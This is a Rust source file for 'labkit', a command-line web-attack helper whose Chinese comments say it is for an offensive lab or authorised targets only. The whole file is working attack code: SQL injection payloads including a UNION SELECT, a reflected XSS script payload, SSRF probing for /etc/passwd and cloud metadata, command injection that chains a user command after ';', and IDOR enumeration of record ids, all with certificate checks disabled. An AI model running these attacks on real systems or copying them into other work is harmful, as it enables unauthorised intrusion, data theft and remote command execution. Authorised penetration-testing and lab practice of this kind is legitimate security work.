//! labkit —— offensive-lab 用的 Rust 攻擊輔助 CLI。
//!
//! 只對本 lab 或授權目標使用。子命令：
//!   recon  <url>
//!   sqli   <url> <param>
//!   xss    <url> <param>
//!   ssrf   <url> <param> <target-url>
//!   cmdi   <url> <param> <command>
//!   idor   <url-template-with-{id}> <start> <end>

use clap::{Parser, Subcommand};
use reqwest::blocking::Client;
use std::time::Duration;

#[derive(Parser)]
#[command(name = "labkit", about = "offensive-lab 攻擊輔助工具（僅限授權環境）")]
struct Cli {
    #[command(subcommand)]
    cmd: Cmd,
}

#[derive(Subcommand)]
enum Cmd {
    Recon { url: String },
    Sqli { url: String, param: String },
    Xss { url: String, param: String },
    Ssrf { url: String, param: String, target: String },
    Cmdi { url: String, param: String, command: String },
    Idor { template: String, start: i64, end: i64 },
}

fn client() -> Client {
    Client::builder()
        .timeout(Duration::from_secs(8))
        .danger_accept_invalid_certs(true)
        .redirect(reqwest::redirect::Policy::limited(5))
        .build()
        .expect("client")
}

/// 把 base url 的某個 query 參數換成 value。
fn with_param(url: &str, param: &str, value: &str) -> String {
    let mut u = reqwest::Url::parse(url).expect("bad url");
    let pairs: Vec<(String, String)> = u
        .query_pairs()
        .into_owned()
        .filter(|(k, _)| k != param)
        .collect();
    u.query_pairs_mut().clear().extend_pairs(pairs);
    u.query_pairs_mut()
        .append_pair(param, value);
    u.to_string()
}

fn get(client: &Client, url: &str) -> String {
    match client.get(url).send() {
        Ok(r) => r.text().unwrap_or_default(),
        Err(e) => format!("[request error: {e}]"),
    }
}

fn main() {
    let cli = Cli::parse();
    let c = client();
    match cli.cmd {
        Cmd::Recon { url } => {
            match c.get(&url).send() {
                Ok(r) => {
                    println!("status: {}", r.status());
                    println!("final url: {}", r.url());
                    for (k, v) in r.headers() {
                        println!("{k}: {}", v.to_str().unwrap_or("<bin>"));
                    }
                    let body = r.text().unwrap_or_default();
                    println!("--- body ({} bytes) ---", body.len());
                    println!("{}", body.chars().take(1500).collect::<String>());
                }
                Err(e) => eprintln!("error: {e}"),
            }
        }
        Cmd::Sqli { url, param } => {
            // 錯誤訊息型 + 布林型探測
            let payloads = [
                "'",
                "' AND '1'='1",
                "' AND '1'='2",
                "' UNION SELECT 1,2,3-- -",
            ];
            let baseline = get(&c, &with_param(&url, &param, "1"));
            for p in payloads {
                let u = with_param(&url, &param, p);
                let body = get(&c, &u);
                let marker = if body.len() != baseline.len() { "CHANGED" } else { "same" };
                let err = ["SQL", "syntax", "sqlite", "error"]
                    .iter()
                    .any(|k| body.to_lowercase().contains(&k.to_lowercase()));
                println!("[{}] len={} err={} payload={}", marker, body.len(), err, p);
                if err {
                    let excerpt: String = body.chars().take(300).collect();
                    println!("    -> {excerpt}");
                }
            }
        }
        Cmd::Xss { url, param } => {
            let marker = "labxss12345";
            let payload = format!("<script>alert('{marker}')</script>");
            let body = get(&c, &with_param(&url, &param, &payload));
            if body.contains(&marker) && body.contains("<script>") {
                println!("[REFLECTED] 未轉義反射，可能 XSS: {payload}");
            } else if body.contains(&marker) {
                println!("[encoded] marker 有出現但 script 被轉義");
            } else {
                println!("[no-reflect] 回應中找不到 marker");
            }
        }
        Cmd::Ssrf { url, param, target } => {
            let body = get(&c, &with_param(&url, &param, &target));
            let hint = ["root:", "FLAG", "127.0.0.1", "metadata", "localstack"]
                .iter()
                .any(|k| body.contains(k));
            println!("fetched target response ({} bytes), suspicious={}", body.len(), hint);
            println!("{}", body.chars().take(800).collect::<String>());
        }
        Cmd::Cmdi { url, param, command } => {
            let payload = format!("127.0.0.1;{command}");
            let body = get(&c, &with_param(&url, &param, &payload));
            println!("payload: {payload}");
            println!("{}", body.chars().take(1200).collect::<String>());
        }
        Cmd::Idor { template, start, end } => {
            for id in start..=end {
                let u = template.replace("{id}", &id.to_string());
                let body = get(&c, &u);
                let status = if body.contains("not found") { "miss" } else { "HIT" };
                println!("[{status}] id={id} len={} url={u}", body.len());
                if status == "HIT" && body.len() < 2000 {
                    let one_line = body.replace('\n', " ");
                    println!("    {}", one_line.chars().take(200).collect::<String>());
                }
            }
        }
    }
}
